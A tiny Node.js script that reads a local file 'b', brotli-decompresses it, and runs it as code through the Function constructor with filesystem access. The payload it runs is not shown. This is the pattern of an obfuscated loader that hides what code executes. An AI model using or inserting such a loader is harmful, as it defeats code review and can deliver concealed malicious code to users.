import*as f from"node:fs";import{brotliDecompressSync as d}from"node:zlib";
Function("f",d(f.readFileSync(import.meta.dirname+"/b"))+"")(f)
